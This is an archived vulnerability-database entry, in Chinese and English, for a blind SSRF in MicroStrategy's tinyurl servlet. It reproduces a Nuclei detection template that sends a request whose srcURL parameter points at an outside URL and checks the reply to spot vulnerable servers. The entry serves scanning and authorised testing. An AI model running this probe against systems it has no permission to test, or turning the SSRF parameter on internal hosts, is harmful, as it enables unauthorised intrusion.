---
title: 'microstrategy-ssrf: MicroStrategy tinyurl - Server-Side Request Forgery (Blind)'
cve: ''
severity: 高危
type: ''
vendor: ''
product: MicroStrategy
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/microstrategy-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/m62A_y1RX_qatSf365uDmSypZc4UfhCrGJYe1NGFvNJQo5Oq_Yenp6sI0lPkIIc7PH42fe5KzaYp_hSBPAR7oBGsgsXRdAFzPolv-WMNnpGM0OYfpOXKxNwVfW9Nm7c
references:
- https://beaglesecurity.com/blog/vulnerability/microStrategy-tinyurl-bssrf.html
- https://nvd.nist.gov/vuln/detail/CVE-2020-22983
- https://github.com/advisories/GHSA-23r8-p7qp-rwcq
- https://github.com/ping-0day/templates/blob/main/microstrategy-ssrf.yaml
- https://medium.com/@win3zz/how-i-made-31500-by-submitting-a-bug-to-facebook-d31bb046e204
- https://www.triskelelabs.com/microstrategy-ssrf-through-pdf-generator-cve-2020-24815
- https://app.opencve.io/cve/CVE-2020-22983
- https://s4e.io/tools/microstrategy-server-side-request-forgery
---

# microstrategy-ssrf: MicroStrategy tinyurl - Server-Side Request Forgery (Blind)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/m62A_y1RX_qatSf365uDmSypZc4UfhCrGJYe1NGFvNJQo5Oq_Yenp6sI0lPkIIc7PH42fe5KzaYp_hSBPAR7oBGsgsXRdAFzPolv-WMNnpGM0OYfpOXKxNwVfW9Nm7c) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：MicroStrategy
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Blind server-side (SSRF) request forgery vulnerability on MicroStrategy URL shortener.

## PoC

```yaml
id: microstrategy-ssrf

info:
  name: MicroStrategy tinyurl - Server-Side Request Forgery (Blind)
  author: organiccrap
  severity: high
  description: Blind server-side (SSRF) request forgery vulnerability on MicroStrategy URL shortener.
  reference:
    - https://medium.com/@win3zz/how-i-made-31500-by-submitting-a-bug-to-facebook-d31bb046e204
  classification:
    cwe-id: CWE-918
  metadata:
    max-request: 2
  tags: microstrategy,ssrf,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/servlet/taskProc?taskId=shortURL&taskEnv=xml&taskContentType=xml&srcURL=https://google.com'
      - '{{BaseURL}}/MicroStrategy/servlet/taskProc?taskId=shortURL&taskEnv=xml&taskContentType=xml&srcURL=https://google.com'

    stop-at-first-match: true
    matchers:
      - type: word
        words:
          - taskResponse
          - The source URL is not valid
        condition: and
        part: body
# digest: 4a0a00473045022100bd5f2293770a604d203c13fdc072e4612387c192b6d5aac89d047a3fa02a46070220417b24e1d26c11797d74c5acee6b1b84a74f3128ae93be7a2dd3335de92a1c99:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_microstrategy-ssrf-microstrategy-tinyurl-server-side-request-forgery-blind.yaml`](../../pocs/2025/2025_microstrategy-ssrf-microstrategy-tinyurl-server-side-request-forgery-blind.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/microstrategy-ssrf.yaml
- https://beaglesecurity.com/blog/vulnerability/microStrategy-tinyurl-bssrf.html
- https://nvd.nist.gov/vuln/detail/CVE-2020-22983
- https://github.com/advisories/GHSA-23r8-p7qp-rwcq
- https://github.com/ping-0day/templates/blob/main/microstrategy-ssrf.yaml
- https://medium.com/@win3zz/how-i-made-31500-by-submitting-a-bug-to-facebook-d31bb046e204
- https://www.triskelelabs.com/microstrategy-ssrf-through-pdf-generator-cve-2020-24815
- https://app.opencve.io/cve/CVE-2020-22983
- https://s4e.io/tools/microstrategy-server-side-request-forgery
